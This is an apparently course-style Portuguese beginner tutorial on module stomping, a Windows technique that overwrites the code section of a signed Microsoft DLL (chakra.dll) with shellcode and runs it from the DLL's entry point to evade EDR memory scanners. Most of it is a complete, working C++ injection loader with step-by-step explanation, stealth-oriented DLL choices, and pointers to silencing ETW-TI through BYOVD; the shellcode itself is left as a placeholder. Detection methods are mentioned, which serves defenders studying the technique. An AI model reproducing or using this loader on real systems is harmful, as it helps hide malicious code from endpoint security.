# 📘 5.9 — Module Stomping: Injeção sob o Manto de uma DLL Legítima — Nível Iniciante

> **Objetivo:** Entender o que é o Module Stomping, por que ele evita a detecção que o `VirtualAlloc` sofre, como escolher uma DLL legítima (ex: `chakra.dll`), como carregá-la sem inicializar (`DONT_RESOLVE_DLL_REFERENCES`), e como sobrescrever a seção `.text` com shellcode e executar. Escrito para quem nunca ouviu falar de Module Stomping, de `MEM_IMAGE` ou de `DONT_RESOLVE_DLL_REFERENCES`.

---

## 🧩 1. O Conceito (com suas palavras)

Quando você usa `VirtualAlloc` para alocar memória para shellcode, o Windows marca essa região como **`MEM_PRIVATE`** (uma alocação privada anônima, sem arquivo de suporte). Qualquer EDR ou analisador de memória (PE-Sieve, Moneta, Windows Defender) que examine essa região vê um **indicador clássico de shellcode**: uma região executável, sem arquivo de suporte no disco. É **visivelmente ilegítimo**.

O **Module Stomping** é uma técnica que evita isso. Em vez de alocar memória privada, você **sobrescreve a seção de código (`.text`) de uma DLL legítima e assinada** (ex: `chakra.dll`) com o shellcode, e executa a partir do **ponto de entrada** dessa DLL. O shellcode reside em memória **mapeada a partir de uma DLL da Microsoft real e assinada** — **não** em memória anônima.

**Por que isso importa?**
Porque, para um analisador de memória que classifica regiões por tipo, o shellcode **se parece com uma DLL normal**. A região é **`MEM_IMAGE`** (suportada por um arquivo no disco), com proteção **`PAGE_EXECUTE_READ`** (normal para `.text`), e o `AllocationBase` aponta para a base da DLL. A primeira verificação (tipo e proteção) **não sinaliza**.

**Analogia:** O `VirtualAlloc` é como **comprar um terreno baldio** e construir uma casa (todo mundo vê que a casa é nova). O Module Stomping é como **comprar uma casa antiga** (com escritura de uma construtora legítima) e **modificar o interior**. A fachada (a DLL) é legítima; o interior (o shellcode) é o que você quer.

---

## 🧠 2. A Lógica: Como o Module Stomping Funciona (Passo a Passo)

### 2.1 MEM_IMAGE vs. MEM_PRIVATE

**Após o `VirtualAlloc`:**
```c
VirtualQuery(shellcode_address, &mbi, sizeof(mbi));
mbi.Type = MEM_PRIVATE;               // sem arquivo de suporte
mbi.Protect = PAGE_EXECUTE_READWRITE; // IOC
mbi.AllocationBase = shellcode_address;
```

**Após o Module Stomping:**
```c
VirtualQuery(shellcode_address, &mbi, sizeof(mbi));
mbi.Type = MEM_IMAGE;                 // suportado por chakra.dll
mbi.Protect = PAGE_EXECUTE_READ;      // normal para .text
mbi.AllocationBase = chakra_dll_base; // base da DLL
```

### 2.2 A Segunda Verificação

Os analisadores de memória verificam `Type` e `Protect` e encontram uma **DLL assinada normal**. A heurística de primeira passagem **não a sinaliza**.

A **segunda verificação** — comparar os bytes da DLL na memória com o arquivo em disco — **revela a sobrescrita**. Ferramentas como o **PE-Sieve** percorrem todos os módulos carregados e verificam as diferenças de bytes. Mas essa verificação é **mais custosa** e nem sempre é realizada em tempo real.

### 2.3 A Seleção da DLL

A DLL de destino deve ser:

- **Assinada pela Microsoft** — não por terceiros, que podem não estar na cadeia de confiança do processo.
- **Raramente carregada** — se a DLL já estiver carregada por outro componente, você pode estar modificando um código que está em uso ativo.
- **Seção `.text` suficientemente grande** — deve comportar o shellcode.
- **Não monitorada ativamente** — evite `ntdll.dll`, `kernel32.dll` e `KernelBase.dll`: esses arquivos são verificados ativamente pelos EDRs e qualquer modificação é imediatamente suspeita.

**`chakra.dll`** atende a estes critérios: possui assinatura digital da Microsoft, era o mecanismo JavaScript legado do Edge (Chakra antes da versão 8), raramente é carregado em processos limpos e tem uma grande seção de código. Sua presença em um processo que não usa os componentes legados do Edge é um tanto suspeita, mas menos do que modificar o `ntdll`.

**Outras opções comuns:** `version.dll`, `wldp.dll`, `clbcatq.dll`.

### 2.4 `DONT_RESOLVE_DLL_REFERENCES`

```c
LoadLibraryExA("chakra.dll", nullptr, DONT_RESOLVE_DLL_REFERENCES);
```

Essa flag mapeia a DLL para o espaço de endereçamento do processo, mas:

- **Não liga com `DllMain`** (`DLL_PROCESS_ATTACH`).
- **Não resolve as importações** da DLL (seu IAT não foi corrigido).
- A DLL **ainda é adicionada à lista de módulos PEB** e é **`MEM_IMAGE`** suportada.

**Sem essa flag**, `LoadLibraryA("chakra.dll")` faria a DLL ser **totalmente inicializada**, seu construtor seria chamado e qualquer código de inicialização seria executado. Como vamos **sobrescrever o código da DLL de qualquer forma**, precisamos apenas da **memória mapeada** — não de uma DLL em funcionamento.

**Uso legítimo:** esta flag é usada por ferramentas de carregamento de recursos que precisam ler os recursos de uma DLL sem executá-la. A combinação de `DONT_RESOLVE_DLL_REFERENCES` seguida imediatamente por um `VirtualProtect` na DLL carregada é **incomum** e pode ser alvo de assinatura.

### 2.5 Os 5 Passos do Module Stomping

**Passo 1 — Carregar a DLL (somente o mapa):**
```c
uintptr_t image_base = reinterpret_cast<uintptr_t>(
    LoadLibraryExA("chakra.dll", nullptr, DONT_RESOLVE_DLL_REFERENCES));
```
`image_base` é o endereço base do mapeamento da DLL. A região é **`MEM_IMAGE`**, com suporte `chakra.dll` em disco.

**Passo 2 — Analisar os cabeçalhos PE para encontrar `.text`:**
```c
PIMAGE_NT_HEADERS nt_header = reinterpret_cast<PIMAGE_NT_HEADERS>(
    image_base + reinterpret_cast<PIMAGE_DOS_HEADER>(image_base)->e_lfanew);

PIMAGE_SECTION_HEADER sec_header = IMAGE_FIRST_SECTION(nt_header);

for (int i = 0; i < nt_header->FileHeader.NumberOfSections; i++) {
    if (strcmp(reinterpret_cast<char*>(sec_header[i].Name), ".text") == 0) {
        sec_header = &sec_header[i];
        break;
    }
}
```
`sec_header->VirtualAddress` fornece o deslocamento da base da DLL até o início da seção `.text`. `sec_header->SizeOfRawData` é o tamanho da seção, usado como intervalo para `VirtualProtect`.

**Passo 3 — Resolver o Ponto de Entrada e a Base da Seção:**
```c
ScEntry entry = reinterpret_cast<ScEntry>(
    image_base + nt_header->OptionalHeader.AddressOfEntryPoint);

image_base = image_base + sec_header->VirtualAddress;  // .text start
```
O shellcode será gravado em `entry` — o endereço do ponto de entrada da DLL. O ponto de entrada normalmente está dentro de `.text`. Após `entry()` a chamada de, a execução salta diretamente para o shellcode.

**Nota:** `image_base` aqui, o valor foi reatribuído para apontar para o **início da seção `.text`** (para `VirtualProtect` fins de demonstração), e não para a base da DLL. Isso é importante — a variável **muda de significado**.

**Passo 4 — A pisada:**
```c
DWORD protection = 0;

// Torna .text gravável
VirtualProtect(
    reinterpret_cast<LPVOID>(image_base),  // base da seção .text
    sec_header->SizeOfRawData,             // tamanho total da seção
    PAGE_READWRITE,
    &protection                            // salva a proteção original
);

// Sobrescreve o ponto de entrada com o shellcode
memcpy(reinterpret_cast<void*>(entry), shellcode, sizeof(shellcode));

// Restaura a proteção original (PAGE_EXECUTE_READ para .text)
VirtualProtect(
    reinterpret_cast<LPVOID>(image_base),
    sec_header->SizeOfRawData,
    protection,                            // restaura a original
    &protection
);
```
Depois disso: os bytes do shellcode estão no endereço do ponto de entrada. A proteção é restaurada **`PAGE_EXECUTE_READ`**. O analisador de memória vê a memória **com suporte de imagem** com proteção normal.

**O código DLL original no ponto de entrada é sobrescrito permanentemente.** A DLL deixa de ser funcional para o propósito original.

**Passo 5 — Executar:**
```c
entry(nullptr);
```
Chama o endereço do ponto de entrada (que agora contém o shellcode) com um argumento nulo. O shellcode é executado a partir da **`MEM_IMAGE`** memória com **`PAGE_EXECUTE_READ`** proteção.

---

## 💻 3. O Código: Module Stomping (Linha por Linha)

Aqui está o código do curso, explicado linha por linha.

```cpp
#include <windows.h>
#include <stdio.h>

// O shellcode (ex: calc.exe do msfvenom, ou um shellcode PIC do Stardust)
unsigned char shellcode[] = { /* ... */ };

typedef void (*ScEntry)(void*);

int main() {
    // Passo 1: Carrega a DLL (somente o mapa)
    uintptr_t image_base = reinterpret_cast<uintptr_t>(
        LoadLibraryExA("chakra.dll", nullptr, DONT_RESOLVE_DLL_REFERENCES)
    );

    // Passo 2: Analisa os cabeçalhos PE para encontrar .text
    PIMAGE_NT_HEADERS nt_header = reinterpret_cast<PIMAGE_NT_HEADERS>(
        image_base + reinterpret_cast<PIMAGE_DOS_HEADER>(image_base)->e_lfanew
    );
    PIMAGE_SECTION_HEADER sec_header = IMAGE_FIRST_SECTION(nt_header);

    for (int i = 0; i < nt_header->FileHeader.NumberOfSections; i++) {
        if (strcmp(reinterpret_cast<char*>(sec_header[i].Name), ".text") == 0) {
            sec_header = &sec_header[i];
            break;
        }
    }

    // Passo 3: Resolve o ponto de entrada e a base da seção
    ScEntry entry = reinterpret_cast<ScEntry>(
        image_base + nt_header->OptionalHeader.AddressOfEntryPoint
    );
    image_base = image_base + sec_header->VirtualAddress;  // início da .text

    // Passo 4: A pisada (sobrescreve o ponto de entrada)
    DWORD protection = 0;
    VirtualProtect(reinterpret_cast<LPVOID>(image_base),
                   sec_header->SizeOfRawData,
                   PAGE_READWRITE, &protection);
    memcpy(reinterpret_cast<void*>(entry), shellcode, sizeof(shellcode));
    VirtualProtect(reinterpret_cast<LPVOID>(image_base),
                   sec_header->SizeOfRawData,
                   protection, &protection);

    // Passo 5: Executa
    entry(nullptr);

    return 0;
}
```

**O que cada linha faz:**
- `LoadLibraryExA("chakra.dll", nullptr, DONT_RESOLVE_DLL_REFERENCES)` → mapeia a DLL sem inicializar.
- `PIMAGE_DOS_HEADER` / `PIMAGE_NT_HEADERS` → os cabeçalhos PE da DLL.
- `IMAGE_FIRST_SECTION(nt_header)` → a primeira seção.
- `strcmp(sec_header[i].Name, ".text") == 0` → encontra a seção `.text`.
- `entry = image_base + AddressOfEntryPoint` → o ponto de entrada da DLL.
- `image_base = image_base + sec_header->VirtualAddress` → o início da `.text`.
- `VirtualProtect(..., PAGE_READWRITE, ...)` → torna a `.text` gravável.
- `memcpy(entry, shellcode, sizeof(shellcode))` → sobrescreve o ponto de entrada com o shellcode.
- `VirtualProtect(..., protection, ...)` → restaura a proteção original.
- `entry(nullptr)` → executa o shellcode.

---

## 🔬 4. O Teste (O Que Fazer para Provar que Entendeu)

1. **Compile** o código do curso (x64, Visual Studio).
2. **Rode** o programa. O shellcode deve executar (ex: a calculadora deve abrir).
3. **Abra o `Process Hacker`** e veja a região de memória do shellcode. O `Type` deve ser **`MEM_IMAGE`** (não `MEM_PRIVATE`), e o `AllocationBase` deve apontar para a `chakra.dll`.
4. **Conclusão:** Se o shellcode executou e a região é `MEM_IMAGE`, você **entendeu** o Module Stomping.

---

## ⚠️ 5. O Que Pode Dar Errado (e Como Corrigir)

- **A `LoadLibraryExA` falha:** verifique se a `chakra.dll` está no sistema (Windows 10/11).
- **O ponto de entrada não é encontrado:** verifique se a seção `.text` foi encontrada corretamente.
- **O shellcode não executa:** verifique se a proteção foi restaurada para `PAGE_EXECUTE_READ` e se o `entry` aponta para o lugar certo.
- **O EDR vê:** o `VirtualProtect` na seção de código de uma DLL assinada é o **sinal mais forte**. Processos legítimos **não modificam** as seções de código de DLLs assinadas em tempo de execução. O **ETW-TI** captura `NtProtectVirtualMemory` com o endereço e a nova proteção. O **PE-Sieve**, o **Moneta** e ferramentas similares percorrem todos os módulos carregados e comparam os bytes na memória com a DLL em disco; no ponto de entrada, os bytes serão **completamente diferentes**. A flag `DONT_RESOLVE_DLL_REFERENCES` é legítima, mas **incomum**; combinada com um `VirtualProtect` na mesma DLL imediatamente após o carregamento, a sequência de comportamento é **suspeita**. Alguns produtos EDR monitoram especificamente o carregamento do arquivo `chakra.dll` em processos que não são navegadores, seguido por uma modificação no código.

---

## 📚 6. Para Ir Além (O Que Estudar Depois)

- **Module Stomping com DLL já carregada:** em vez de `LoadLibraryExA`, encontre uma DLL que já está carregada no processo (ex: `version.dll`) e sobrescreva a `.text` dela.
- **Module Stomping com DLL menos conhecida:** escolha uma DLL menos visada que a `chakra.dll` (ex: `wldp.dll`, `clbcatq.dll`).
- **ETW-TI silencing:** estude como silenciar o ETW-TI (módulo BYOVD) para evitar a detecção do `VirtualProtect`.
- **PE-Sieve / Moneta:** estude como essas ferramentas detectam a manipulação de módulos.

